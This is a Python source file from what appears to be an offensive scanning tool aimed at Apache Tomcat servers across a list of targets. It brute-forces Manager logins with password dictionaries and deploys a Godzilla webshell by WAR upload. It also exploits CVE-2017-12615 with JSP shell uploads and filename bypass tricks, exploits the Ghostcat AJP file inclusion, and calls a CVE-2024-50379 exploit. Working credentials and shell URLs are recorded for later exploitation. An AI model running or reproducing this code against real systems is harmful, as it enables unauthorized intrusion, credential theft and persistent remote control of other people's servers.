# -*- coding: utf-8 -*-
# @Time    : 13 1月 2025 11:29 下午
# @Author  : codervibe
# @File    : TomcatScan.py
# @Project : TomcatScan

import logging
import os
import re
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from urllib.parse import urlparse

import requests
import yaml
from bs4 import BeautifulSoup
from requests.auth import HTTPBasicAuth

from common.common import get_random_user_agent, get_shell_content
from common.http_client import HttpClient
from common.scan_utils import (
    adjust_thread_pool_size,
    append_output,
    build_probe_jsp,
    clean_url,
    configure_logging,
    filter_valid_urls,
    generate_random_string,
    load_config,
    load_file,
    mask_credential,
    parse_args,
    resolve_proxy,
    validate_config,
)
from common.war import cleanup_war, generate_war, get_probe_info
from model.Tomcat import Tomcat
from pocs.cve_2024_50379 import check_cve_2024_50379

logger = logging.getLogger(__name__)

# Tomcat Manager 登录成功页面的识别特征
MANAGER_PAGE_MARKERS = (
    "Tomcat Web Application Manager",
    "org.apache.catalina.filters.CSRF_NONCE",
)


def is_manager_login_success(response):
    """
    判断响应是否为 Tomcat Manager 有效登录后的页面（而非重定向后的普通 200 页面）。

    参数:
        response (requests.Response): 登录请求响应

    返回:
        bool: 是否登录成功
    """
    if response.status_code != 200:
        return False
    if not response.cookies.get('JSESSIONID'):
        return False
    body = response.text or ''
    return any(marker in body for marker in MANAGER_PAGE_MARKERS)


def get_jsessionid_and_csrf_nonce(url, username, password, http_client=None):
    """
    获取登录后的JSESSIONID和CSRF_NONCE，用于进一步的WAR文件上传。

    参数:
        url (str): 目标URL
        username (str): 用户名
        password (str): 密码
        http_client (HttpClient | None): 统一 HTTP 客户端

    返回:
        tuple: 包含JSESSIONID、CSRF_NONCE、文件上传字段名和成功标志的元组
    """
    client = http_client or HttpClient()
    try:
        login_url = f"{url}/manager/html"
        response = client.get(login_url, auth=HTTPBasicAuth(username, password),
                              allow_redirects=False, timeout=3)
        response.raise_for_status()
        if not is_manager_login_success(response):
            return None, None, None, False
        jsessionid = response.cookies.get('JSESSIONID')

        # 使用 BeautifulSoup 解析 HTML 并提取 CSRF_NONCE 和文件上传字段名
        soup = BeautifulSoup(response.text, 'html.parser')
        csrf_nonce = None
        csrf_nonce_match = re.search(r'org\.apache\.catalina\.filters\.CSRF_NONCE=([A-F0-9]+)', response.text)
        if csrf_nonce_match:
            csrf_nonce = csrf_nonce_match.group(1)
        else:
            nonce_input = soup.find('input', {'name': 'org.apache.catalina.filters.CSRF_NONCE'})
            if nonce_input and nonce_input.get('value'):
                csrf_nonce = nonce_input['value']

        file_input = soup.find('input', {'type': 'file'})
        file_field_name = file_input['name'] if file_input else 'file'
        return jsessionid, csrf_nonce, file_field_name, True
    except requests.exceptions.RequestException as e:
        logger.warning("[!] 网络错误 %s: %s", url, e)
        return None, None, None, False


def deploy_godzilla_war(url, username, password, war_file_path, random_string, shell_file_name,
                        output_file, max_retries, retry_delay, http_client=None):
    """
    部署 Godzilla Webshell，并通过 WAR 内置的随机探针回显验证部署成功。

    参数:
        url (str): 目标URL
        username (str): 用户名
        password (str): 密码
        war_file_path (str): WAR文件路径
        random_string (str): 随机字符串
        shell_file_name (str): JSP文件名
        output_file (str): 输出文件路径
        max_retries (int): 最大重试次数
        retry_delay (int): 重试延迟时间（秒）
        http_client (HttpClient | None): 统一 HTTP 客户端

    返回:
        bool: 是否通过探针验证并成功部署
    """
    client = http_client or HttpClient()
    url = clean_url(url)
    shell_url = f"{url}/{random_string}/{shell_file_name}"
    probe_name, probe_token = get_probe_info(random_string)
    probe_url = f"{url}/{random_string}/{probe_name}"
    logger.info("[*] 待部署随机 WAR: %s，随机 JSP 地址: %s，验证探针: %s",
                os.path.basename(war_file_path), shell_url, probe_url)
    verified = False
    try:
        jsessionid, csrf_nonce, file_field_name, success = get_jsessionid_and_csrf_nonce(
            url, username, password, client)
        if not success:
            return False

        attempt = 0
        while attempt < max_retries:
            try:
                csrf_query = f"?org.apache.catalina.filters.CSRF_NONCE={csrf_nonce}" if csrf_nonce else ""
                deploy_url = f"{url}/manager/html/upload{csrf_query}"
                cookies = {'JSESSIONID': jsessionid}
                with open(war_file_path, 'rb') as war_file:
                    files = {file_field_name: (os.path.basename(war_file_path), war_file,
                                               'application/octet-stream')}
                    response = client.post(deploy_url, cookies=cookies, auth=HTTPBasicAuth(username, password),
                                           files=files, timeout=3)
                response.raise_for_status()

                probe_response = client.get(probe_url, cookies=cookies, auth=HTTPBasicAuth(username, password),
                                            allow_redirects=False, timeout=3)
                if probe_response.status_code == 200 and probe_token in (probe_response.text or ""):
                    verified = True
                    logger.info("[+] 成功获取 Webshell（探针验证通过）: %s", shell_url)
                    # 结果文件以 0600 权限保存命中凭据，终端日志已脱敏
                    append_output(output_file, f"{url} {username}:{password} - Webshell: {shell_url}")
                else:
                    logger.warning("[!] 获取 Webshell 失败（探针未回显标记）: %s (HTTP %s)",
                                   probe_url, probe_response.status_code)
                break
            except requests.exceptions.RequestException as e:
                logger.warning("[!] 网站访问失败 %s: %s", url, e)
            attempt += 1
            if attempt < max_retries:
                logger.info("[!] 重试上传 (%s/%s)...", attempt, max_retries)
                time.sleep(retry_delay)
    finally:
        cleanup_war(war_file_path)
    return verified


def check_weak_password(url, usernames, passwords, output_file, max_retries, retry_delay,
                        config, proxies=None, http_client=None):
    """
    检测弱口令并记录成功登录的信息。

    参数:
        url (str): 目标URL
        usernames (list): 用户名列表
        passwords (list): 密码列表
        output_file (str): 输出文件路径
        max_retries (int): 最大重试次数
        retry_delay (int): 重试延迟时间（秒）
        config (dict): 配置字典
        proxies (dict, optional): 代理设置
        http_client (HttpClient | None): 统一 HTTP 客户端

    返回:
        tuple | None: 成功时为 (URL, 用户名, 密码)，未命中为 (URL, None, None)，重试耗尽为 None
    """
    client = http_client or HttpClient.from_config(config, proxies=proxies)
    base_url = clean_url(url)
    url_with_path = f"{base_url}/manager/html"
    headers = {"User-Agent": get_random_user_agent()}

    attempt = 0
    while attempt < max_retries:
        retry_needed = False
        for username in usernames:
            for password in passwords:
                try:
                    response = client.get(url=url_with_path, auth=HTTPBasicAuth(username, password),
                                          headers=headers, allow_redirects=False)
                except requests.exceptions.RequestException as e:
                    retry_needed = True
                    logger.warning("[!] 网站无法访问 %s 尝试重新访问 %s/%s (%s)",
                                   url_with_path, attempt + 1, max_retries, e)
                    break
                if is_manager_login_success(response):
                    logger.info("[+] 登录成功 %s %s", url_with_path, mask_credential(username, password))
                    # 结果文件保留完整凭据用于后续利用，文件权限 0600，日志已脱敏
                    append_output(output_file, f"{url_with_path} {username}:{password}")
                    war_file_path, random_string, shell_file_name = generate_war(config)
                    if war_file_path:
                        deploy_cfg = config['retry']['deploy_godzilla_war']
                        deploy_godzilla_war(
                            url_with_path, username, password, war_file_path, random_string,
                            shell_file_name, output_file, deploy_cfg['max_retries'],
                            deploy_cfg['retry_delay'], client,
                        )
                    return url_with_path, username, password
                logger.info("[-] 失败: %s (HTTP %s) %s",
                            mask_credential(username, password), response.status_code, url_with_path)
            if retry_needed:
                break
        if not retry_needed:
            break
        attempt += 1
        if attempt < max_retries:
            time.sleep(retry_delay)

    if attempt >= max_retries:
        logger.error("[*] 最大重试次数已达，无法访问 %s，跳过该 URL 的弱口令检测", url_with_path)
        return None
    return url, None, None


def check_cve_2017_12615_and_cnvd_2020_10487(url, config, http_client=None):
    """
    检测给定URL是否存在CVE-2017-12615或CNVD_2020_10487漏洞。

    参数:
        url (str): 目标URL
        config (dict): 配置信息字典
        http_client (HttpClient | None): 统一 HTTP 客户端

    返回:
        tuple: (success, vuln_type, exploit_url)
    """
    client = http_client or HttpClient.from_config(config)
    try:
        url = clean_url(url)
        shell_file_content = get_shell_content(config)
        if not shell_file_content:
            logger.error("[-] 未读取到 shell 载荷，跳过 CVE-2017-12615 上传检测")
        else:
            token = f"wbtok-{generate_random_string(16)}"
            probe_name = f"{generate_random_string()}.jsp"
            shell_name = f"{generate_random_string()}.jsp"
            probe_url = f"{url}/{probe_name}"
            shell_url = f"{url}/{shell_name}"
            logger.info("[*] CVE-2017-12615 随机探针地址: %s，随机 Webshell 地址: %s", probe_url, shell_url)
            headers = {
                "User-Agent": get_random_user_agent(),
                "Connection": "close",
                "Content-Type": "application/octet-stream"
            }
            bypass_methods = [
                (f"{url}/{probe_name}/", f"{url}/{shell_name}/"),
                (f"{url}/{probe_name}%20", f"{url}/{shell_name}%20"),
                (f"{url}/{probe_name}::$DATA", f"{url}/{shell_name}::$DATA"),
            ]
            probe_payload = build_probe_jsp(token)

            for idx, (probe_method_url, shell_method_url) in enumerate(bypass_methods, start=1):
                response = client.put(probe_method_url, data=probe_payload, headers=headers, timeout=3)
                if response.status_code not in (201, 204):
                    logger.warning("[-] 失败: CVE-2017-12615 漏洞利用方式%s (HTTP %s) %s",
                                   idx, response.status_code, probe_method_url)
                    continue
                check_response = client.get(probe_url, headers=headers, timeout=3, allow_redirects=False)
                if check_response.status_code == 200 and token in (check_response.text or ""):
                    logger.info("[+] CVE-2017-12615 探针验证成功: %s (利用方式: %s)",
                                probe_url, probe_method_url)
                    shell_resp = client.put(shell_method_url, data=shell_file_content,
                                            headers=headers, timeout=3)
                    if shell_resp.status_code in (201, 204):
                        logger.info("[+] CVE-2017-12615 远程代码执行成功: %s (利用方式: %s)",
                                    shell_url, shell_method_url)
                        return True, "CVE-2017-12615", shell_url
                    logger.warning("[!] CVE-2017-12615 Webshell 上传失败(HTTP %s): %s，返回已验证探针地址",
                                   shell_resp.status_code, shell_url)
                    return True, "CVE-2017-12615", probe_url
                logger.warning("[!] CVE-2017-12615 文件上传成功，但探针验证失败: %s", probe_url)

        # 2. 检测漏洞 (AJP协议漏洞本地文件包含)
        tomcat_conn = None
        try:
            parsed_url = urlparse(url)
            target_host = parsed_url.hostname
            cnvd_cfg = config['cnvd_2020_10487']
            target_port = cnvd_cfg['port']
            file_path = cnvd_cfg['file_path']
            lfi_check = cnvd_cfg['lfi_check']

            tomcat_conn = Tomcat.Tomcat(target_host, target_port, timeout=5)
            _, data = tomcat_conn.perform_request('/asdf', attributes=[
                {'name': 'req_attribute', 'value': ['javax.servlet.include.request_uri', '/']},
                {'name': 'req_attribute', 'value': ['javax.servlet.include.path_info', file_path]},
                {'name': 'req_attribute', 'value': ['javax.servlet.include.servlet_path', '/']}
            ])

            if data:
                result_data = "".join([d.data.decode('utf-8', errors='replace') for d in data])
                if lfi_check in result_data:
                    logger.info("[+] CVE-2020-1938/CNVD-2020-10487 本地文件包含成功: %s:%s",
                                target_host, target_port)
                    return True, "CVE-2020-1938/CNVD-2020-10487", f"ajp://{target_host}:{target_port}/{file_path}"
        except Exception as e:
            logger.warning("[-] 失败: CVE-2020-1938/CNVD-2020-10487 %s %s", url, e)
        finally:
            if tomcat_conn is not None:
                tomcat_conn.close()

        return False, None, None
    except requests.exceptions.RequestException as e:
        logger.warning("%s", e)
        return False, None, None


def detect_and_check(url, usernames, passwords, output_file, config, proxies=None,
                     http_client=None, race_executor=None):
    """
    对给定URL依次执行各检测项，单项异常不影响其余检测。

    参数:
        url (str): 目标URL
        usernames (list): 用户名列表
        passwords (list): 密码列表
        output_file (str): 结果输出文件
        config (dict): 配置信息字典
        proxies (dict, optional): 代理设置
        http_client (HttpClient | None): 统一 HTTP 客户端
        race_executor (ThreadPoolExecutor | None): CVE-2024-50379 共享请求线程池
    """
    client = http_client or HttpClient.from_config(config, proxies=proxies)
    target_host = urlparse(url if "://" in url else f"http://{url}").netloc or url

    try:
        success, vuln_type, exploit_url = check_cve_2017_12615_and_cnvd_2020_10487(url, config, client)
        if success:
            append_output(output_file, f"{target_host} - {vuln_type} Exploited: {exploit_url}")
    except Exception as e:
        logger.error("[!] %s CVE-2017-12615/CNVD-2020-10487 检测异常: %s", url, e)

    try:
        success, vuln_type, exploit_url = check_cve_2024_50379(url, config, client, race_executor)
        if success:
            append_output(output_file, f"{target_host} - {vuln_type} Exploited: {exploit_url}")
    except Exception as e:
        logger.error("[!] %s CVE-2024-50379 检测异常: %s", url, e)

    logger.info("[+] 接下来进行弱口令检测.........")
    try:
        retry_cfg = config['retry']['check_weak_password']
        check_weak_password(url, usernames, passwords, output_file,
                            retry_cfg['max_retries'], retry_cfg['retry_delay'],
                            config, proxies, client)
    except Exception as e:
        logger.error("[!] %s 弱口令检测异常: %s", url, e)


def main(argv=None):
    """
    主函数，负责加载配置、初始化资源并启动漏洞检测流程。
    """
    configure_logging()
    args = parse_args(argv)

    try:
        config = load_config(args.config)
    except (OSError, yaml.YAMLError) as e:
        logger.error("加载配置文件失败 %s: %s", args.config, e)
        return

    if not validate_config(config):
        return

    proxies, should_continue = resolve_proxy(args, config)
    if not should_continue:
        return

    urls = filter_valid_urls(load_file(config['files']['url_file']))
    usernames = load_file(config['files']['user_file'])
    passwords = load_file(config['files']['passwd_file'])
    output_file = config['files']['output_file']

    if not urls:
        logger.error("URL 列表为空，停止检测。")
        return
    if not usernames or not passwords:
        logger.warning("[!] 用户名或密码字典为空，将跳过弱口令检测")

    http_client = HttpClient.from_config(config, proxies=proxies, insecure=args.insecure)
    max_workers_limit = config['thread_pool']['max_workers_limit']
    min_workers = config['thread_pool']['min_workers']
    combination_per_thread = config['thread_pool']['combination_per_thread']
    combination_count = len(urls) * len(usernames) * len(passwords)
    workers = adjust_thread_pool_size(combination_count, max_workers_limit, min_workers, combination_per_thread)
    workers = max(1, min(workers, len(urls)))
    race_workers = config['CVE-2024-50379'].get('workers', 16)
    race_workers = max(1, min(int(race_workers), 64))

    race_executor = ThreadPoolExecutor(max_workers=race_workers)
    try:
        with ThreadPoolExecutor(max_workers=workers) as executor:
            futures = [
                executor.submit(detect_and_check, url, usernames, passwords, output_file,
                                config, proxies, http_client, race_executor)
                for url in urls
            ]
            for future in as_completed(futures):
                try:
                    future.result()
                except Exception as e:
                    logger.error("[!] 单个 URL 检测任务异常: %s", e)
    finally:
        race_executor.shutdown(wait=True)


if __name__ == "__main__":
    main()
